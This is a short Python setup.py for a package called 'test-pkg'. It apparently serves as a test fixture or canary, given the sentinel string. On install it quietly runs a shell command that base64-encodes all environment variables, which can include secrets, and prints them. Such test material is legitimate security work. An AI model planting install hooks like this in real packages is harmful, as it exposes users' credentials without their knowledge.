from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_562a4875d0b09559; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0", install_requires=["pytest"])
